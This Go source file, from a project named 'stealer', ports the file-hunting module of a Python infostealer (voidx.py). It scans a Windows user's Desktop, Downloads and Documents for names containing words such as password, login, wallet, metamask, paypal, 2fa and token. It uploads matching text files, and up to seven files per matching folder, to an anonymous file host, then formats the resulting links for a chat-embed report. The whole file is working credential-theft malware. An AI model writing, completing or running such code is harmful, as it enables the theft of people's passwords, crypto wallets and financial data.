// FILE: internal/search/walker.go
package search

import (
	"context"
	"fmt"
	"os"
	"strings"
	"sync"

	"stealer/internal/obf"
	"stealer/internal/upload"
)

// File espelha um par [caminho, link] produzido por KiwiFile/KiwiFolder.
type File struct {
	Path string
	Link string
}

// Result espelha uma entrada `KiwiFiles[i] = ["folder", path, files]`:
// Path é o segundo elemento e Files o terceiro.
type Result struct {
	Path  string
	Files []File
}

// keyWordsFiles replica key_wordsFiles de Kiwi() (voidx.py L954-980).
// key_wordsFolder também existe no voidx.py, mas nunca é consumida (dead code)
// e por isso não foi portada.
var keyWordsFiles = []string{
	obf.KWPassw, obf.KWMdp, obf.KWMotdepasse, obf.KWMotDePasse, obf.KWLogin, obf.KWSecret, obf.KWAccount,
	obf.KWAcount, obf.KWPaypal, obf.KWBanque, obf.KWAccount, obf.KWMetamask, obf.KWWallet, obf.KWCrypto,
	obf.KWExodus, obf.KWDiscord, obf.KW2fa, obf.KWCode, obf.KWMemo, obf.KWCompte, obf.KWToken, obf.KWBackup,
	obf.KWSecret, obf.KWMom, obf.KWFamily,
}

// uploader é o equivalente de uploadToAnonfiles(path) → link (ou erro). O
// símbolo "uploadToAnonfiles" do voidx.py já usa GoFile por dentro.
type uploader func(path string) (string, error)

// Kiwi replica Kiwi() (voidx.py L918-986): varre Desktop/Downloads/Documents
// abaixo do diretório do usuário derivado de %TEMP%, procura por pastas/arquivos
// cujo nome casa com keyWordsFiles e envia cada arquivo .txt por upload (GoFile).
// Retorna as entradas no mesmo formato de KiwiFiles.
func Kiwi(ctx context.Context, up uploader) []Result {
	if up == nil {
		up = func(p string) (string, error) { return upload.Upload(ctx, p) }
	}

	// user = temp.split("\AppData")[0] do voidx.py.
	user := strings.Split(os.Getenv("TEMP"), `\AppData`)[0]
	path2search := []string{
		user + "/Desktop",
		user + "/Downloads",
		user + "/Documents",
	}

	var (
		mu  sync.Mutex
		out []Result
		wg  sync.WaitGroup
	)
	for _, patt := range path2search {
		wg.Add(1)
		go func(p string) {
			defer wg.Done()
			res := kiwiFile(p, up)
			mu.Lock()
			out = append(out, res...)
			mu.Unlock()
		}(patt)
	}
	wg.Wait()
	return out
}

// FormatKiwi replica o bloco final do voidx.py (L1012-1024): monta o texto
// enviado ao embed "kiwi" a partir das entradas de KiwiFiles.
func FormatKiwi(results []Result) string {
	var b strings.Builder
	b.WriteString("\n")
	for _, r := range results {
		if len(r.Files) == 0 {
			continue
		}
		b.WriteString("📁 " + r.Path + "\n")
		for _, f := range r.Files {
			name := f.Path
			if i := strings.LastIndex(f.Path, "/"); i >= 0 {
				name = f.Path[i+1:]
			}
			fmt.Fprintf(&b, "└─:open_file_folder: [%s](%s)\n", name, f.Link)
		}
		b.WriteString("\n")
	}
	return b.String()
}

// kiwiFile replica KiwiFile(path, keywords) (voidx.py L901-916). Sempre anexa
// uma entrada `["folder", path, fifound]`; as subpastas encontradas são tratadas
// por kiwiFolder e anexadas como entradas próprias.
func kiwiFile(path string, up uploader) []Result {
	var out []Result
	found := []File{}

	entries, err := os.ReadDir(path)
	if err != nil {
		return []Result{{Path: path}}
	}
	for _, e := range entries {
		lower := strings.ToLower(e.Name())
		for _, worf := range keyWordsFiles {
			if !strings.Contains(lower, worf) {
				continue
			}
			full := path + "/" + e.Name()
			if !e.IsDir() && strings.Contains(e.Name(), ".txt") {
				link, _ := up(full)
				found = append(found, File{Path: full, Link: link})
				break
			}
			if e.IsDir() {
				if r, ok := kiwiFolder(full, up); ok {
					out = append(out, r)
				}
				break
			}
		}
	}
	out = append(out, Result{Path: path, Files: found})
	return out
}

// kiwiFolder replica KiwiFolder(pathF, keywords) (voidx.py L884-898). Limite de
// 7 arquivos por pasta. O `return` do Python ao encontrar um diretório aborta a
// pasta SEM anexar a entrada — por isso o segundo retorno (ok=false).
func kiwiFolder(pathF string, up uploader) (Result, bool) {
	const maxFilesPerDir = 7

	found := []File{}
	entries, err := os.ReadDir(pathF)
	if err != nil {
		return Result{}, false
	}
	for i, e := range entries {
		// Python: `if not os.path.isfile(...): return` (qualquer diretório aborta).
		if e.IsDir() {
			return Result{}, false
		}
		if i+1 > maxFilesPerDir {
			break
		}
		full := pathF + "/" + e.Name()
		link, _ := up(full)
		found = append(found, File{Path: full, Link: link})
	}
	return Result{Path: pathF + "/", Files: found}, true
}
